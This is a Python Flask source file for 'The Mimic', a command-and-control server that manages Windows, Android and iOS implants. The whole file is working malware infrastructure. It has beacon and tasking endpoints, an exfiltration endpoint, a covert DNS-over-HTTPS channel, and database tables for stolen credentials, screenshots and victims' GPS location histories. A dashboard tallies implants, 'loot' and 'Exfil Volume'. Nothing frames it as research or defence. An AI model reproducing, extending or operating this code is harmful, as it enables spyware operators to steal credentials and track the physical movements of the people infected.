"""
The Mimic — Unified C2 Server
Handles Windows, Android, and iOS implants from a single server.
Extends the original mimic_server.py with mobile support,
GPS tracking dashboard, and cross-platform operator console.

Dependencies: Flask (pip install flask)

Endpoints:
  /                           — Web dashboard (auto-refresh)
  /api/v1/check               — Beacon endpoint (all platforms)
  /api/v1/telemetry           — Data exfiltration endpoint
  /api/v1/dns                 — DoH-style beacon handler
  /api/v1/fcm/register        — FCM token registration
  /api/v1/location/<session>  — GPS data endpoint
  /api/v1/task                — Task queuing
  /ws                         — WebSocket C2 (persistent)
"""
import os
import sys
import json
import time
import struct
import base64
import hashlib
import sqlite3
import threading
from datetime import datetime, timedelta
from pathlib import Path
from collections import defaultdict

try:
    from flask import Flask, request, Response, jsonify, render_template_string
except ImportError:
    print("pip install flask")
    sys.exit(1)


# ============================================================
# UNIFIED LOOT DATABASE
# ============================================================

class UnifiedLootDB:
    """SQLite-backed storage for all implant data across all platforms."""

    def __init__(self, db_path="mimic_loot.db"):
        self.db_path = db_path
        self._init_db()

    def _init_db(self):
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        c.executescript("""
            CREATE TABLE IF NOT EXISTS implants (
                session_id TEXT PRIMARY KEY,
                platform TEXT DEFAULT 'unknown',
                first_seen REAL,
                last_seen REAL,
                hostname TEXT,
                username TEXT,
                machine_type TEXT,
                device_info TEXT,
                assessment TEXT,
                ip_address TEXT,
                fcm_token TEXT,
                status TEXT DEFAULT 'active'
            );

            CREATE TABLE IF NOT EXISTS beacons (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id TEXT,
                timestamp REAL,
                ip_address TEXT,
                platform TEXT,
                raw_data TEXT
            );

            CREATE TABLE IF NOT EXISTS loot (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id TEXT,
                timestamp REAL,
                loot_type TEXT,
                metadata TEXT,
                data BLOB,
                priority INTEGER DEFAULT 5,
                platform TEXT
            );

            CREATE TABLE IF NOT EXISTS tasking (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id TEXT,
                created REAL,
                opcode INTEGER,
                payload BLOB,
                delivered INTEGER DEFAULT 0,
                result BLOB
            );

            CREATE TABLE IF NOT EXISTS locations (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id TEXT,
                timestamp REAL,
                latitude REAL,
                longitude REAL,
                accuracy REAL,
                altitude REAL,
                speed REAL,
                source TEXT
            );

            CREATE TABLE IF NOT EXISTS screenshots (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id TEXT,
                timestamp REAL,
                window_title TEXT,
                image_data BLOB,
                platform TEXT
            );

            CREATE TABLE IF NOT EXISTS credentials (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id TEXT,
                timestamp REAL,
                cred_type TEXT,
                source TEXT,
                data TEXT,
                priority INTEGER DEFAULT 5
            );

            CREATE INDEX IF NOT EXISTS idx_loot_session ON loot(session_id);
            CREATE INDEX IF NOT EXISTS idx_loot_type ON loot(loot_type);
            CREATE INDEX IF NOT EXISTS idx_locations_session ON locations(session_id);
            CREATE INDEX IF NOT EXISTS idx_beacons_session ON beacons(session_id);
            CREATE INDEX IF NOT EXISTS idx_credentials_session ON credentials(session_id);
        """)
        conn.commit()
        conn.close()

    def _conn(self):
        conn = sqlite3.connect(self.db_path)
        conn.row_factory = sqlite3.Row
        return conn

    # --- Implant Management ---

    def register_beacon(self, session_id, ip_address, platform="unknown", raw_data=""):
        conn = self._conn()
        c = conn.cursor()
        now = time.time()

        c.execute("SELECT session_id FROM implants WHERE session_id = ?", (session_id,))
        if c.fetchone():
            c.execute(
                "UPDATE implants SET last_seen = ?, ip_address = ?, status = 'active' "
                "WHERE session_id = ?",
                (now, ip_address, session_id)
            )
        else:
            c.execute(
                "INSERT INTO implants (session_id, platform, first_seen, last_seen, ip_address) "
                "VALUES (?,?,?,?,?)",
                (session_id, platform, now, now, ip_address)
            )

        c.execute(
            "INSERT INTO beacons (session_id, timestamp, ip_address, platform, raw_data) "
            "VALUES (?,?,?,?,?)",
            (session_id, now, ip_address, platform, raw_data)
        )

        conn.commit()
        conn.close()

    def update_implant(self, session_id, **kwargs):
        conn = self._conn()
        c = conn.cursor()
        updates = []
        params = []
        for key, val in kwargs.items():
            if val is not None:
                updates.append(f"{key} = ?")
                params.append(json.dumps(val) if isinstance(val, dict) else val)
        if updates:
            params.append(session_id)
            c.execute(
                f"UPDATE implants SET {', '.join(updates)} WHERE session_id = ?",
                params
            )
            conn.commit()
        conn.close()

    def list_implants(self, platform=None):
        conn = self._conn()
        c = conn.cursor()
        if platform:
            c.execute("SELECT * FROM implants WHERE platform = ? ORDER BY last_seen DESC", (platform,))
        else:
            c.execute("SELECT * FROM implants ORDER BY last_seen DESC")
        rows = [dict(r) for r in c.fetchall()]
        conn.close()
        return rows

    def get_implant(self, session_id):
        conn = self._conn()
        c = conn.cursor()
        c.execute("SELECT * FROM implants WHERE session_id = ?", (session_id,))
        row = c.fetchone()
        conn.close()
        return dict(row) if row else None

    # --- Loot ---

    def store_loot(self, session_id, loot_type, data, metadata=None,
                   priority=5, platform="unknown"):
        conn = self._conn()
        c = conn.cursor()
        c.execute(
            "INSERT INTO loot (session_id, timestamp, loot_type, metadata, data, priority, platform) "
            "VALUES (?,?,?,?,?,?,?)",
            (session_id, time.time(), loot_type, json.dumps(metadata or {}),
             data if isinstance(data, bytes) else data.encode(), priority, platform)
        )
        conn.commit()
        conn.close()

    def get_loot(self, session_id=None, loot_type=None, limit=100):
        conn = self._conn()
        c = conn.cursor()
        query = ("SELECT id, session_id, timestamp, loot_type, metadata, "
                 "length(data) as data_size, priority, platform FROM loot WHERE 1=1")
        params = []
        if session_id:
            query += " AND session_id = ?"
            params.append(session_id)
        if loot_type:
            query += " AND loot_type = ?"
            params.append(loot_type)
        query += " ORDER BY priority ASC, timestamp DESC LIMIT ?"
        params.append(limit)
        c.execute(query, params)
        rows = [dict(r) for r in c.fetchall()]
        conn.close()
        return rows

    def get_loot_data(self, loot_id):
        conn = self._conn()
        c = conn.cursor()
        c.execute("SELECT data FROM loot WHERE id = ?", (loot_id,))
        row = c.fetchone()
        conn.close()
        return row["data"] if row else None

    # --- Tasking ---

    def queue_task(self, session_id, opcode, payload=b""):
        conn = self._conn()
        c = conn.cursor()
        c.execute(
            "INSERT INTO tasking (session_id, created, opcode, payload) VALUES (?,?,?,?)",
            (session_id, time.time(), opcode, payload)
        )
        conn.commit()
        conn.close()

    def get_pending_task(self, session_id):
        conn = self._conn()
        c = conn.cursor()
        c.execute(
            "SELECT id, opcode, payload FROM tasking "
            "WHERE session_id = ? AND delivered = 0 ORDER BY created ASC LIMIT 1",
            (session_id,)
        )
        row = c.fetchone()
        if row:
            c.execute("UPDATE tasking SET delivered = 1 WHERE id = ?", (row["id"],))
            conn.commit()
            conn.close()
            return row["opcode"], row["payload"] or b""
        conn.close()
        return None, None

    # --- Location Tracking ---

    def store_location(self, session_id, lat, lon, accuracy=0,
                       altitude=0, speed=0, source="gps"):
        conn = self._conn()
        c = conn.cursor()
        c.execute(
            "INSERT INTO locations (session_id, timestamp, latitude, longitude, "
            "accuracy, altitude, speed, source) VALUES (?,?,?,?,?,?,?,?)",
            (session_id, time.time(), lat, lon, accuracy, altitude, speed, source)
        )
        conn.commit()
        conn.close()

    def get_locations(self, session_id, limit=1000, since=None):
        conn = self._conn()
        c = conn.cursor()
        query = "SELECT * FROM locations WHERE session_id = ?"
        params = [session_id]
        if since:
            query += " AND timestamp >= ?"
            params.append(since)
        query += " ORDER BY timestamp DESC LIMIT ?"
        params.append(limit)
        c.execute(query, params)
        rows = [dict(r) for r in c.fetchall()]
        conn.close()
        return rows

    def get_latest_location(self, session_id):
        conn = self._conn()
        c = conn.cursor()
        c.execute(
            "SELECT * FROM locations WHERE session_id = ? ORDER BY timestamp DESC LIMIT 1",
            (session_id,)
        )
        row = c.fetchone()
        conn.close()
        return dict(row) if row else None

    # --- Credentials ---

    def store_credential(self, session_id, cred_type, source, data, priority=5):
        conn = self._conn()
        c = conn.cursor()
        c.execute(
            "INSERT INTO credentials (session_id, timestamp, cred_type, source, data, priority) "
            "VALUES (?,?,?,?,?,?)",
            (session_id, time.time(), cred_type, source,
             json.dumps(data) if isinstance(data, dict) else data, priority)
        )
        conn.commit()
        conn.close()

    def get_credentials(self, session_id=None, cred_type=None, limit=500):
        conn = self._conn()
        c = conn.cursor()
        query = "SELECT * FROM credentials WHERE 1=1"
        params = []
        if session_id:
            query += " AND session_id = ?"
            params.append(session_id)
        if cred_type:
            query += " AND cred_type = ?"
            params.append(cred_type)
        query += " ORDER BY priority ASC, timestamp DESC LIMIT ?"
        params.append(limit)
        c.execute(query, params)
        rows = [dict(r) for r in c.fetchall()]
        conn.close()
        return rows

    # --- Statistics ---

    def get_stats(self):
        conn = self._conn()
        c = conn.cursor()

        stats = {}
        c.execute("SELECT COUNT(*) FROM implants")
        stats["total_implants"] = c.fetchone()[0]

        c.execute("SELECT COUNT(*) FROM implants WHERE last_seen > ?",
                  (time.time() - 600,))
        stats["active_implants"] = c.fetchone()[0]

        c.execute("SELECT platform, COUNT(*) FROM implants GROUP BY platform")
        stats["by_platform"] = {row[0]: row[1] for row in c.fetchall()}

        c.execute("SELECT COUNT(*) FROM loot")
        stats["total_loot"] = c.fetchone()[0]

        c.execute("SELECT SUM(length(data)) FROM loot")
        total = c.fetchone()[0]
        stats["total_loot_bytes"] = total or 0

        c.execute("SELECT COUNT(*) FROM credentials")
        stats["total_credentials"] = c.fetchone()[0]

        c.execute("SELECT COUNT(*) FROM locations")
        stats["total_locations"] = c.fetchone()[0]

        conn.close()
        return stats


# ============================================================
# FLASK APPLICATION
# ============================================================

app = Flask(__name__)
db = UnifiedLootDB()


# --- Dashboard ---

DASHBOARD_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>The Mimic — C2 Dashboard</title>
    <meta http-equiv="refresh" content="30">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { background: #0a0a0a; color: #00ff41; font-family: 'Courier New', monospace; padding: 20px; }
        h1 { color: #00ff41; border-bottom: 1px solid #333; padding-bottom: 10px; margin-bottom: 20px; }
        h2 { color: #00cc33; margin: 20px 0 10px; }
        .stats { display: flex; gap: 20px; flex-wrap: wrap; margin-bottom: 20px; }
        .stat-box { background: #111; border: 1px solid #333; padding: 15px; min-width: 150px; }
        .stat-value { font-size: 2em; color: #00ff41; }
        .stat-label { color: #666; font-size: 0.8em; }
        table { width: 100%; border-collapse: collapse; margin: 10px 0; }
        th, td { padding: 8px 12px; text-align: left; border-bottom: 1px solid #222; }
        th { color: #00cc33; background: #111; }
        tr:hover { background: #111; }
        .platform-windows { color: #4fc3f7; }
        .platform-android { color: #66bb6a; }
        .platform-ios { color: #ef5350; }
        .status-active { color: #00ff41; }
        .status-stale { color: #ff9800; }
        .status-dead { color: #f44336; }
        .gps-link { color: #ffeb3b; text-decoration: none; }
        .gps-link:hover { text-decoration: underline; }
    </style>
</head>
<body>
    <h1>THE MIMIC &mdash; Unified C2</h1>

    <div class="stats">
        <div class="stat-box">
            <div class="stat-value">{{ stats.total_implants }}</div>
            <div class="stat-label">Total Implants</div>
        </div>
        <div class="stat-box">
            <div class="stat-value">{{ stats.active_implants }}</div>
            <div class="stat-label">Active (10min)</div>
        </div>
        <div class="stat-box">
            <div class="stat-value">{{ stats.total_credentials }}</div>
            <div class="stat-label">Credentials</div>
        </div>
        <div class="stat-box">
            <div class="stat-value">{{ stats.total_loot }}</div>
            <div class="stat-label">Loot Items</div>
        </div>
        <div class="stat-box">
            <div class="stat-value">{{ "%.1f"|format(stats.total_loot_bytes / 1048576) }} MB</div>
            <div class="stat-label">Exfil Volume</div>
        </div>
        <div class="stat-box">
            <div class="stat-value">{{ stats.total_locations }}</div>
            <div class="stat-label">GPS Points</div>
        </div>
    </div>

    <h2>Platforms</h2>
    <div class="stats">
        {% for platform, count in stats.by_platform.items() %}
        <div class="stat-box">
            <div class="stat-value platform-{{ platform }}">{{ count }}</div>
            <div class="stat-label">{{ platform|upper }}</div>
        </div>
        {% endfor %}
    </div>

    <h2>Implants</h2>
    <table>
        <tr>
            <th>Session</th>
            <th>Platform</th>
            <th>Status</th>
            <th>IP</th>
            <th>Host/Device</th>
            <th>Type</th>
            <th>Last Seen</th>
            <th>GPS</th>
        </tr>
        {% for imp in implants %}
        <tr>
            <td>{{ imp.session_id[:12] }}...</td>
            <td class="platform-{{ imp.platform }}">{{ imp.platform }}</td>
            <td class="{{ 'status-active' if imp.age < 600 else 'status-stale' if imp.age < 3600 else 'status-dead' }}">
                {{ 'ACTIVE' if imp.age < 600 else 'STALE' if imp.age < 3600 else 'DEAD' }}
            </td>
            <td>{{ imp.ip_address or '?' }}</td>
            <td>{{ imp.hostname or imp.session_id[:8] }}</td>
            <td>{{ imp.machine_type or '?' }}</td>
            <td>{{ imp.last_seen_fmt }}</td>
            <td>
                {% if imp.has_gps %}
                <a class="gps-link" href="/api/v1/location/{{ imp.session_id }}">[MAP]</a>
                {% endif %}
            </td>
        </tr>
        {% endfor %}
    </table>

    <h2>Recent Loot</h2>
    <table>
        <tr>
            <th>Time</th>
            <th>Session</th>
            <th>Platform</th>
            <th>Type</th>
            <th>Size</th>
            <th>Priority</th>
        </tr>
        {% for loot in recent_loot %}
        <tr>
            <td>{{ loot.time_fmt }}</td>
            <td>{{ loot.session_id[:12] }}...</td>
            <td class="platform-{{ loot.platform }}">{{ loot.platform }}</td>
            <td>{{ loot.loot_type }}</td>
            <td>{{ loot.data_size_fmt }}</td>
            <td>{{ loot.priority }}</td>
        </tr>
        {% endfor %}
    </table>

    <p style="color: #333; margin-top: 40px; text-align: center;">
        The Mimic &mdash; 2026
    </p>
</body>
</html>
"""


@app.route("/")
def dashboard():
    stats = db.get_stats()
    implants = db.list_implants()
    now = time.time()

    for imp in implants:
        imp["age"] = now - (imp["last_seen"] or now)
        imp["last_seen_fmt"] = datetime.fromtimestamp(
            imp["last_seen"]).strftime("%H:%M:%S") if imp["last_seen"] else "never"
        imp["has_gps"] = db.get_latest_location(imp["session_id"]) is not None

    recent_loot = db.get_loot(limit=20)
    for loot in recent_loot:
        loot["time_fmt"] = datetime.fromtimestamp(
            loot["timestamp"]).strftime("%H:%M:%S") if loot["timestamp"] else "?"
        size = loot.get("data_size", 0) or 0
        if size > 1048576:
            loot["data_size_fmt"] = f"{size / 1048576:.1f} MB"
        elif size > 1024:
            loot["data_size_fmt"] = f"{size / 1024:.1f} KB"
        else:
            loot["data_size_fmt"] = f"{size} B"

    return render_template_string(DASHBOARD_HTML,
                                  stats=stats, implants=implants,
                                  recent_loot=recent_loot)


# --- Beacon Endpoint ---

@app.route("/api/v1/check", methods=["POST"])
def beacon():
    """Universal beacon endpoint for all platforms."""
    try:
        data = request.get_json(force=True)
        session_id = data.get("id")
        if not session_id:
            return jsonify({"status": "error"}), 400

        # Detect platform from beacon data
        platform = "unknown"
        if "v" in data:
            version = data["v"]
            if version.startswith("A"):
                platform = "android"
            elif version.startswith("M"):
                platform = "ios"
            elif version.startswith("W"):
                platform = "windows"

        # Register beacon
        db.register_beacon(
            session_id, request.remote_addr,
            platform=platform,
            raw_data=json.dumps(data)
        )

        # Store any inline data
        if data.get("data"):
            try:
                payload = base64.b64decode(data["data"])
                db.store_loot(session_id, "beacon_data", payload,
                              platform=platform)
            except Exception:
                pass

        # Check for pending tasks
        opcode, payload = db.get_pending_task(session_id)
        if opcode is not None:
            response_data = struct.pack("B", opcode) + (payload or b"")
            return jsonify({
                "status": "ok",
                "cmd": base64.b64encode(response_data).decode(),
            })

        return jsonify({"status": "ok"})

    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500


# --- Telemetry / Exfil Endpoint ---

@app.route("/api/v1/telemetry", methods=["POST"])
def telemetry():
    """Data exfiltration endpoint."""
    try:
        data = request.get_json(force=True)
        session_id = data.get("id")
        data_type = data.get("type", "generic")
        payload = data.get("payload")

        if not session_id or not payload:
            return jsonify({"status": "error"}), 400

        decoded = base64.b64decode(payload)

        # Detect platform
        implant = db.get_implant(session_id)
        platform = implant["platform"] if implant else "unknown"

        # Route to appropriate storage
        if data_type == "credentials":
            try:
                creds = json.loads(decoded)
                if isinstance(creds, list):
                    for cred in creds:
                        db.store_credential(
                            session_id,
                            cred.get("type", "unknown"),
                            cred.get("source", "unknown"),
                            cred.get("data", {}),
                            cred.get("priority", 5)
                        )
                else:
                    db.store_credential(session_id, data_type, "implant", creds)
            except json.JSONDecodeError:
                db.store_loot(session_id, data_type, decoded, platform=platform)

        elif data_type == "location":
            try:
                loc = json.loads(decoded)
                db.store_location(
                    session_id,
                    loc.get("lat", 0), loc.get("lon", 0),
                    loc.get("accuracy", 0), loc.get("altitude", 0),
                    loc.get("speed", 0), loc.get("source", "unknown")
                )
            except Exception:
                db.store_loot(session_id, data_type, decoded, platform=platform)

        elif data_type == "assessment":
            try:
                assessment = json.loads(decoded)
                db.update_implant(session_id, assessment=assessment)
                if "device_info" in assessment:
                    db.update_implant(session_id, device_info=assessment["device_info"])
                if "classification" in assessment:
                    db.update_implant(
                        session_id,
                        machine_type=assessment["classification"].get("type")
                    )
            except Exception:
                pass
            db.store_loot(session_id, data_type, decoded, priority=0, platform=platform)

        else:
            db.store_loot(session_id, data_type, decoded, platform=platform)

        return jsonify({"status": "ok"})

    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500


# --- GPS Location Endpoint ---

@app.route("/api/v1/location/<session_id>")
def location(session_id):
    """Get location history for an implant."""
    limit = request.args.get("limit", 1000, type=int)
    since = request.args.get("since", None, type=float)

    locations = db.get_locations(session_id, limit=limit, since=since)
    latest = db.get_latest_location(session_id)

    return jsonify({
        "session_id": session_id,
        "latest": latest,
        "history": locations,
        "count": len(locations),
    })


# --- Task Queuing Endpoint ---

@app.route("/api/v1/task", methods=["POST"])
def task():
    """Queue a task for an implant."""
    try:
        data = request.get_json(force=True)
        session_id = data.get("session_id")
        opcode = data.get("opcode")
        payload = data.get("payload", "")

        if not session_id or opcode is None:
            return jsonify({"status": "error", "msg": "session_id and opcode required"}), 400

        if isinstance(payload, str):
            payload = payload.encode()
        elif isinstance(payload, int):
            payload = str(payload).encode()

        db.queue_task(session_id, opcode, payload)
        return jsonify({"status": "ok", "msg": f"Task queued: opcode={opcode}"})

    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500


# --- FCM Registration ---

@app.route("/api/v1/fcm/register", methods=["POST"])
def fcm_register():
    """Register FCM token for an implant."""
    try:
        data = request.get_json(force=True)
        session_id = data.get("session_id")
        fcm_token = data.get("fcm_token")

        if session_id and fcm_token:
            db.update_implant(session_id, fcm_token=fcm_token)
            return jsonify({"status": "ok"})

        return jsonify({"status": "error"}), 400

    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500


# --- Credential Query ---

@app.route("/api/v1/credentials/<session_id>")
def credentials(session_id):
    """Get harvested credentials for an implant."""
    cred_type = request.args.get("type")
    creds = db.get_credentials(session_id, cred_type=cred_type)
    return jsonify({"session_id": session_id, "credentials": creds})


# --- Implant List ---

@app.route("/api/v1/implants")
def implants_list():
    """List all implants with status."""
    platform = request.args.get("platform")
    implants = db.list_implants(platform=platform)
    return jsonify({"implants": implants, "count": len(implants)})


# --- Statistics ---

@app.route("/api/v1/stats")
def stats():
    """Server-wide statistics."""
    return jsonify(db.get_stats())


# --- DNS-style Beacon (for DoH compatibility) ---

@app.route("/dns-query", methods=["POST"])
def dns_query():
    """Handle DoH-style DNS queries from implants."""
    dns_data = request.data
    if len(dns_data) < 12:
        return Response(b"", content_type="application/dns-message")

    # Parse minimal DNS query to extract session info from subdomain
    try:
        offset = 12
        labels = []
        while offset < len(dns_data) and dns_data[offset] != 0:
            length = dns_data[offset]
            offset += 1
            labels.append(dns_data[offset:offset + length].decode())
            offset += length

        if labels:
            # First label contains encoded session ID
            session_label = labels[0]
            if session_label.startswith("s"):
                session_hash = session_label[1:]
                db.register_beacon(
                    session_hash, request.remote_addr,
                    platform="doh", raw_data=f"dns:{'.'.join(labels)}"
                )

        # Build DNS response (NXDOMAIN or A record with tasking)
        txid = dns_data[0:2]
        response = txid + b"\x81\x80" + b"\x00\x01\x00\x00\x00\x00\x00\x00"
        # Copy question section
        response += dns_data[12:offset + 5]

        return Response(response, content_type="application/dns-message")

    except Exception:
        return Response(b"", content_type="application/dns-message")


# ============================================================
# SERVER ENTRY POINT
# ============================================================

def main():
    import argparse
    parser = argparse.ArgumentParser(description="The Mimic — Unified C2 Server")
    parser.add_argument("--port", type=int, default=8443)
    parser.add_argument("--host", default="0.0.0.0")
    parser.add_argument("--cert", default=None, help="TLS certificate")
    parser.add_argument("--key", default=None, help="TLS private key")
    parser.add_argument("--db", default="mimic_loot.db", help="Database path")
    parser.add_argument("--debug", action="store_true")
    args = parser.parse_args()

    global db
    db = UnifiedLootDB(args.db)

    ssl_ctx = None
    if args.cert and args.key:
        import ssl
        ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ssl_ctx.load_cert_chain(args.cert, args.key)

    print(f"\n"
          f"  THE MIMIC -- Unified C2 Server\n"
          f"  Windows + Android + iOS\n"
          f"  Dashboard: https://localhost:{args.port}\n"
          f"  Database:  {args.db}\n"
          f"  2026\n")

    app.run(
        host=args.host,
        port=args.port,
        debug=args.debug,
        ssl_context=ssl_ctx
    )


if __name__ == "__main__":
    main()
